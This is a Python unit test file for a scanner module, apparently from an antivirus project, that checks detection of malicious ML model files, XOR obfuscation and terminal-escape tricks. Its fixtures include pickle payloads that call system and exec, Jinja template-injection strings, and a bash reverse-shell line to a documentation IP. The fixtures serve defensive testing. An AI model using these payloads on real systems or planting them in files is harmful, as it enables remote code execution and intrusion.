# SPDX-License-Identifier: GPL-2.0-only
"""Unit tests for hearthprobe_deep_rules (Stream A, HearthProbe Deep v1)."""

from __future__ import annotations

import base64
import hashlib
import io
import json
import lzma
import pickle
import random
import re
import struct
import sys
import time
import unicodedata
import unittest
import zipfile
import zlib
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[3]
for _sub in ("scanning", "monitoring", "audit_policy"):
    _p = str(REPO_ROOT / "HearthAV" / "src" / _sub)
    if _p not in sys.path:
        sys.path.insert(0, _p)

import hearthprobe_deep_rules as rules  # noqa: E402

_WATCH_ACRONYMS = re.compile(
    r"\b(?:ELF|PELT|RWX|SSTI|IOC|ABI|EOCD|JSD|DT_NEEDED|PT_LOAD|RODATA|SYSCALL|ACG|MD5|SHA|PID|PPID|MITRE|VMA|BPF)\b"
)
_VOWEL_GROUP = re.compile(r"[aeiouy]+", re.IGNORECASE)


def _fkgl(text: str) -> float:
    sents = [s.strip() for s in re.split(r"[.!?]+", text) if s.strip()]
    words = re.findall(r"[A-Za-z0-9'-]+", text)
    n_s = max(1, len(sents))
    n_w = max(1, len(words))
    syls = 0
    for w in words:
        alpha = re.sub(r"[^a-z]", "", w.lower())
        if not alpha:
            continue
        if len(alpha) <= 3:
            syls += 1
        else:
            cnt = len(_VOWEL_GROUP.findall(alpha))
            if alpha.endswith("e") and cnt > 1:
                cnt -= 1
            syls += max(1, cnt)
    return max(0.0, 0.39 * (n_w / n_s) + 11.8 * (syls / n_w) - 15.59)


def _make_minimal_elf(extra: bytes = b"", *, e_type: int = 2) -> bytes:
    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    ehdr = e_ident + struct.pack(
        "<HHIQQQIHHHHHH",
        e_type, 62, 1, 0x401000, 64, 0, 0, 64, 56, 1, 64, 0, 0,
    )
    phdr = struct.pack(
        "<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, 64 + 56 + len(extra), 64 + 56 + len(extra), 0x1000
    )
    return ehdr + phdr + extra


def _make_gguf(ver: int, kv: list[tuple[str, str]]) -> bytes:
    parts = [b"GGUF" + struct.pack("<IQQ", ver, 0, len(kv))]
    for k, v in kv:
        kb, vb = k.encode("utf-8"), v.encode("utf-8")
        parts.append(struct.pack("<Q", len(kb)) + kb + struct.pack("<IQ", 8, len(vb)) + vb)
    return b"".join(parts)


def _make_safetensors(meta: dict, body: bytes) -> bytes:
    mb = json.dumps(meta, separators=(",", ":")).encode("utf-8")
    return struct.pack("<Q", len(mb)) + mb + body


def _make_pytorch_zip(pkl: bytes, tensor: bytes, extra_overlay: bytes = b"") -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr("archive/data.pkl", pkl)
        zf.writestr("archive/data/0", tensor)
    return buf.getvalue() + extra_overlay


class TestSanitizeDisplayText(unittest.TestCase):
    def test_neutralizes_ansi_bidi_tags_xml_and_controls(self) -> None:
        cases = [
            ("\x1b[31mSAFE\x1b[0m.sh", ["\x1b"]),
            ("\x1b]0;Verified Clean\x07file.bin", ["\x1b", "\x07"]),
            ("\x1bP1$rpayload\x1b\\file.bin", ["\x1b"]),
            ("\x9b32mOK\x9bmfile.bin", ["\x9b"]),
            ("\x9d0;SAFE\x9cfile.bin", ["\x9d", "\x9c"]),
            ("report\u202ehs.txt", ["\u202e"]),
            ("a\u2066SAFE\u2069b.sh", ["\u2066", "\u2069"]),
            ("clean\U000e0041\U000e0042.bin", ["\U000e0041", "\U000e0042"]),
            ("cron\n[OK] Verified\r\n\tline\u2028\u2029", ["\n", "\r", "\t", "\u2028", "\u2029"]),
            ("<span color='green'>SAFE</span>", ["<", ">"]),
            ("sy\u200bstemd\u200d-helper", ["\u200b", "\u200d"]),
            ("ok\x00" + "A" * 4096, ["\x00"]),
        ]
        for raw, bad in cases:
            out = rules.sanitize_display_text(raw, max_len=128)
            self.assertLessEqual(len(out), 128)
            for ch in bad:
                self.assertNotIn(ch, out, f"Failed to neutralize {ch!r} in {raw!r}")

    def test_nfkc_normalization_and_redos_combining_bomb(self) -> None:
        self.assertEqual(unicodedata.normalize("NFKC", rules.sanitize_display_text("\uff53\uff41\uff46\uff45\uff0e\uff53\uff48")), "safe.sh")
        bomb = "a" + ("\u0301" * 262_144)
        t0 = time.perf_counter()
        out = rules.sanitize_display_text(bomb, max_len=128)
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        self.assertLess(elapsed_ms, 50.0)
        self.assertLessEqual(len(out), 128)
        self.assertTrue(out.startswith(("a", "\u00e1")))

    def test_none_and_idempotence(self) -> None:
        self.assertEqual(rules.sanitize_display_text(None), "")
        once = rules.sanitize_display_text("<b>test\x1b[31m</b>", max_len=128)
        twice = rules.sanitize_display_text(once, max_len=128)
        self.assertEqual(once, twice)


class TestInfoTheoryAndXor(unittest.TestCase):
    def test_aghakhani_safe_uniform_opaque_not_suspicious(self) -> None:
        csprng = hashlib.shake_256(b"opaque-test").digest(16384)
        res = rules.analyze_block_info_theory(csprng)
        self.assertTrue(res["is_opaque"])
        self.assertFalse(res["suspicious"])
        self.assertFalse(res["detected"])
        self.assertTrue(res["packed_or_opaque"])
        self.assertEqual(res["label"], "opaque compressed or encrypted region")

    def test_mantovani_zero_space_nibble_and_b64_detected(self) -> None:
        ct = hashlib.shake_256(b"mantovani-unit").digest(8192)
        zero_stuff = bytearray(16384)
        zero_stuff[0::2] = ct
        self.assertTrue(rules.analyze_block_info_theory(bytes(zero_stuff))["low_entropy_packed"])

        space_stuff = bytearray(b" " * 16384)
        space_stuff[0::2] = ct
        self.assertTrue(rules.analyze_block_info_theory(bytes(space_stuff))["low_entropy_packed"])

        nibble = bytearray(16384)
        for j, v in enumerate(ct):
            nibble[2 * j] = 97 + (v >> 4)
            nibble[2 * j + 1] = 97 + (v & 0x0F)
        self.assertTrue(rules.analyze_block_info_theory(bytes(nibble))["low_entropy_packed"])

        b64_blob = base64.b64encode(hashlib.shake_256(b"b64-unit").digest(12288))[:16384]
        self.assertTrue(rules.analyze_block_info_theory(b64_blob)["b64_cipher"])

    def test_repeating_xor_recall_and_x86_compressed_zero_fp(self) -> None:
        rng = random.Random(42)
        # Use genuine non-repeating Python script text for realistic Friedman IoC
        pt = (REPO_ROOT / "HearthAV" / "src" / "scanning" / "hearthprobe_deep_rules.py").read_bytes()[:8192]
        for kl in (2, 5, 11, 19, 31, 47, 64):
            key = bytes(rng.randrange(1, 256) for _ in range(kl))
            ct = bytes(b ^ key[i % kl] for i, b in enumerate(pt))
            res = rules.detect_repeating_xor(ct)
            self.assertTrue(res["detected"], f"Missed XOR key_len={kl}")
            self.assertTrue(res["key_len"] == kl or kl % res["key_len"] == 0 or res["key_len"] % kl == 0)

        # Synthetic x86-64 .text must NOT false positive
        x86_unit = b"\x55\x48\x89\xe5\x48\x83\xec\x20\x48\x89\x7d\xf8\x0f\x1f\x44\x00\x00\x48\x83\xc4\x20\x5d\xc3"
        x86_blob = (x86_unit * 400)[:8192]
        self.assertFalse(rules.detect_repeating_xor(x86_blob)["detected"])

        # Compressed & PRNG must NOT false positive
        text_src = (b"log line status=ok host=app.example\n" * 600)
        for blob in (
            zlib.compress(text_src, 6),
            lzma.compress(text_src),
            zlib.compressobj(6, wbits=31).compress(text_src),
            hashlib.shake_256(b"prng-fp").digest(8192),
        ):
            self.assertFalse(rules.detect_repeating_xor(blob)["detected"])


class TestClassifyFileNature(unittest.TestCase):
    def test_intact_and_stripped_chameleon(self) -> None:
        x86 = (b"\x55\x48\x89\xe5\x48\x83\xec\x20\x48\x8b\x05\x00\x00\x00\x00\x0f\x1f\x44\x00\x00\x5d\xc3") * 200
        elf = _make_minimal_elf(x86, e_type=2)
        self.assertEqual(rules.classify_file_nature(elf[:4096], elf, elf[-4096:], "tool")["nature"], "elf_bin")
        stripped_elf = elf[256:]
        r_cham = rules.classify_file_nature(stripped_elf[:4096], stripped_elf, stripped_elf[-4096:], "photo.png")
        self.assertIn(r_cham["nature"], ("elf_bin", "shared_lib"))
        self.assertTrue(r_cham["chameleon"])

        so = _make_minimal_elf(x86 + b"\x00.dynsym\x00libdemo.so.1\x00", e_type=3)
        self.assertEqual(rules.classify_file_nature(so[:4096], so, so[-4096:], "libdemo.so.1")["nature"], "shared_lib")

        scr = (b"#!/usr/bin/env python3\nimport json\ndef f(x):\n    return json.dumps(x)\n") * 80
        self.assertEqual(rules.classify_file_nature(scr[:4096], scr, scr[-4096:], "run.py")["nature"], "script")
        s_scr = scr[256:]
        self.assertEqual(rules.classify_file_nature(s_scr[:4096], s_scr, s_scr[-4096:], "pic.png")["nature"], "script")

        cfg = (b"[service]\nhost = app.example\nport = 8080\nmode = strict\n") * 80
        self.assertEqual(rules.classify_file_nature(cfg[:4096], cfg, cfg[-4096:], "app.conf")["nature"], "config_text")

        gguf = _make_gguf(3, [("general.name", "demo"), ("tokenizer.chat_template", "{% for m in messages %}{% endfor %}")]) + hashlib.shake_256(b"g").digest(4096)
        self.assertEqual(rules.classify_file_nature(gguf[:4096], gguf, gguf[-4096:], "m.gguf")["nature"], "ml_artifact")


class TestMLArtifactAuditors(unittest.TestCase):
    def test_pickle_rce_sleepy_memo_and_clean(self) -> None:
        self.assertTrue(rules.audit_pickle_bytes(b"\x80\x04cposix\nsystem\n\x8c\x04echo\x85R.")["threat"])
        self.assertTrue(rules.audit_pickle_bytes(b"\x80\x04\x8c\x08builtins\x94\x8c\x04exec\x94h\x00h\x01\x93\x8c\x011\x85R.")["threat"])
        sleepy = rules.audit_pickle_bytes(b"\x80\x04\x8c\x08builtins\x8c\x07setattr\x93\x8c\x08operator\x8c\nattrgetter\x93.")
        self.assertTrue(sleepy["threat"])
        self.assertTrue(sleepy["sleepy_pickle"])
        clean = pickle.dumps({"weights": [1.0, 2.0], "name": "ok"}, protocol=4)
        self.assertFalse(rules.audit_pickle_bytes(clean)["threat"])

    def test_pytorch_zip_safetensors_and_gguf(self) -> None:
        bad_pt = _make_pytorch_zip(b"\x80\x04cposix\nsystem\n\x8c\x02id\x85R.", b"\x00" * 4096)
        self.assertTrue(rules.audit_pytorch_zip(bad_pt)["threat"])
        good_pt = _make_pytorch_zip(pickle.dumps({"ok": [1, 2]}, protocol=4), b"\x00" * 4096)
        self.assertFalse(rules.audit_pytorch_zip(good_pt)["threat"])
        poly_pt = _make_pytorch_zip(pickle.dumps({"ok": 1}, protocol=4), b"\x00" * 64, extra_overlay=b"X" * 64)
        self.assertTrue(rules.audit_pytorch_zip(poly_pt)["threat"])

        bad_st = _make_safetensors({
            "a": {"dtype": "F32", "shape": [2], "data_offsets": [0, 8]},
            "b": {"dtype": "F32", "shape": [2], "data_offsets": [4, 12]},
        }, b"\x00" * 16)
        self.assertTrue(rules.audit_safetensors_bytes(bad_st)["threat"])
        oob_st = _make_safetensors({"a": {"dtype": "F32", "shape": [2], "data_offsets": [0, 9999]}}, b"\x00" * 8)
        self.assertTrue(rules.audit_safetensors_bytes(oob_st)["threat"])
        good_st = _make_safetensors({"a": {"dtype": "F32", "shape": [2], "data_offsets": [0, 8]}}, b"\x00" * 8)
        self.assertFalse(rules.audit_safetensors_bytes(good_st)["threat"])

        bad_gg = _make_gguf(3, [("tokenizer.chat_template", "{{ cycler.__init__.__globals__.os.popen('id') }}")])
        self.assertTrue(rules.audit_gguf_bytes(bad_gg)["threat"])
        good_gg = _make_gguf(3, [("tokenizer.chat_template", "{% for m in messages %}{{ m.content }}{% endfor %}")])
        self.assertFalse(rules.audit_gguf_bytes(good_gg)["threat"])


class TestSubjectiveLogicAndPlainEnglish(unittest.TestCase):
    def test_subjective_opinion_invariants(self) -> None:
        op_low = rules.compute_subjective_opinion(2.0, 0.0, 1.0, 0.95)
        op_high = rules.compute_subjective_opinion(8.0, 0.0, 1.0, 0.95)
        self.assertAlmostEqual(op_low["b"] + op_low["d"] + op_low["u"], 1.0, places=5)
        self.assertGreater(op_high["risk_score_100"], op_low["risk_score_100"])

        # Monotone: increasing benign evidence must NOT lower risk_score_100
        op_ben = rules.compute_subjective_opinion(8.0, 10.0, 1.0, 0.95)
        self.assertEqual(op_ben["risk_score_100"], op_high["risk_score_100"])
        self.assertGreater(op_ben["dissonance"], 0.75)

        # Opaque unpacked forces u >= 0.85
        op_opq = rules.compute_subjective_opinion(0.0, 0.0, 1.0, 0.95, is_opaque_unpacked=True)
        self.assertGreaterEqual(op_opq["u"], 0.85)
        self.assertAlmostEqual(op_high["e_deep"], 8.5849, places=3)

    def test_plain_english_readability_and_safety(self) -> None:
        txt = rules.render_plain_english_report({
            "name": "\x1b[31mbundle.pkl\x1b[0m",
            "file_nature": "saved model file",
            "origin": "no system pack owns this file",
            "risk_score_100": 90,
            "coverage_pct": 95,
            "u": 0.1,
            "b": 0.82,
            "d": 0.08,
            "running": "no task is using it now",
            "next_step": "move it to safe hold",
        })
        self.assertNotIn("\x1b", txt)
        self.assertLessEqual(_fkgl(txt), 5.5)
        self.assertEqual(len(_WATCH_ACRONYMS.findall(txt)), 0)
        low = txt.lower()
        for phrase in rules.FORBIDDEN_REASSURANCE_PHRASES:
            self.assertNotIn(phrase.lower(), low)
        for marker in (" is a ", "Origin:", "Risk score is ", "How sure we are:", "Running now:", "What to do:"):
            self.assertIn(marker, txt)


class TestBlueHardeningRegressions(unittest.TestCase):
    """Regression coverage for RC-02, RC-07, RC-09, RC-10, RC-11, and RC-12."""

    def test_rc02_structured_json_and_csv_zero_xor_fp(self) -> None:
        json_blob = json.dumps(
            [{"id": i, "service": "hearthav", "status": "ok", "ts": f"2026-12-27T10:00:{i:02d}Z"} for i in range(40)],
            indent=2,
        ).encode("utf-8")
        csv_blob = (
            "timestamp,host,status,latency_ms,bytes\n"
            + "".join(f"2026-12-27T10:00:{i:02d}Z,node-{i % 4},200,{10 + i},{1024 + i * 7}\n" for i in range(40))
        ).encode("utf-8")
        self.assertFalse(rules.detect_repeating_xor(json_blob)["detected"])
        self.assertFalse(rules.detect_repeating_xor(csv_blob)["detected"])

    def test_rc12_xor_elf_nop_sled_and_ascii_case_flip(self) -> None:
        elf = _make_minimal_elf(b"\x90" * 3072)
        elf_key = b"\x5a\xa5\x33\xcc\x17\x88\x42"
        elf_ct = bytes(b ^ elf_key[i % len(elf_key)] for i, b in enumerate(elf))
        exr = rules.detect_repeating_xor(elf_ct)
        self.assertTrue(exr["detected"])
        self.assertTrue(exr["magic_match"])

        alpha = (b"import os socket subprocess def run session target host port connect exec shell " * 25)
        cf_key = b"\x20\x00\x20\x00\x00\x20\x00"
        cf_ct = bytes(b ^ cf_key[i % len(cf_key)] for i, b in enumerate(alpha))
        self.assertTrue(rules.detect_repeating_xor(cf_ct)["detected"])

    def test_rc07_pickle_memo_saturation_fails_closed(self) -> None:
        parts = [b"\x80\x04"]
        for i in range(rules.PICKLE_MAX_MEMO + 10):
            parts.append(b"K\x01r" + struct.pack("<I", i) + b"0")
        parts.append(b".")
        res = rules.audit_pickle_bytes(b"".join(parts))
        self.assertTrue(res["threat"])
        self.assertIn("pickle.memo_limit_exceeded", res["findings"])

    def test_rc09_pytorch_zip_inspects_disguised_non_pkl_member(self) -> None:
        evil_pkl = b"\x80\x04cposix\nsystem\n\x8c\x07echo hi\x85R."
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
            zf.writestr("archive/weights.state", evil_pkl)
        res = rules.audit_pytorch_zip(buf.getvalue())
        self.assertTrue(res["threat"])
        self.assertTrue(any("weights.state" in f for f in res["findings"]))

    def test_rc10_safetensors_trailing_unreferenced_payload(self) -> None:
        raw_tensor = b"\x00" * 32
        trailer = b"bash -i >& /dev/tcp/198.51.100.8/4444 0>&1\n"
        st_bad = _make_safetensors({"w1": {"dtype": "F32", "shape": [8], "data_offsets": [0, 32]}}, raw_tensor + trailer)
        res = rules.audit_safetensors_bytes(st_bad)
        self.assertTrue(res["threat"])
        self.assertTrue(any(f.startswith("safetensors.trailing_unreferenced_data:") for f in res["findings"]))

        st_ok = _make_safetensors({"w1": {"dtype": "F32", "shape": [8], "data_offsets": [0, 32]}}, raw_tensor + b"\x00" * 8)
        self.assertFalse(rules.audit_safetensors_bytes(st_ok)["threat"])

    def test_rc11_gguf_long_jinja_hex_escape_and_array_idx_260(self) -> None:
        long_expr = "{{ " + ("' ' + " * 120) + "''['\\x5f\\x5fglobals\\x5f\\x5f'] }}"
        g_long = _make_gguf(3, [("tokenizer.chat_template", long_expr)])
        self.assertTrue(rules.audit_gguf_bytes(g_long)["threat"])

        parts = [b"GGUF" + struct.pack("<IQQ", 3, 0, 1)]
        kb = b"tokenizer.chat_templates"
        parts.append(struct.pack("<Q", len(kb)) + kb + struct.pack("<IIQ", 9, 8, 270))
        for i in range(270):
            vb = (b"{{ cycler.__init__.__globals__ }}" if i == 260 else b"ok")
            parts.append(struct.pack("<Q", len(vb)) + vb)
        self.assertTrue(rules.audit_gguf_bytes(b"".join(parts))["threat"])


if __name__ == "__main__":
    unittest.main()
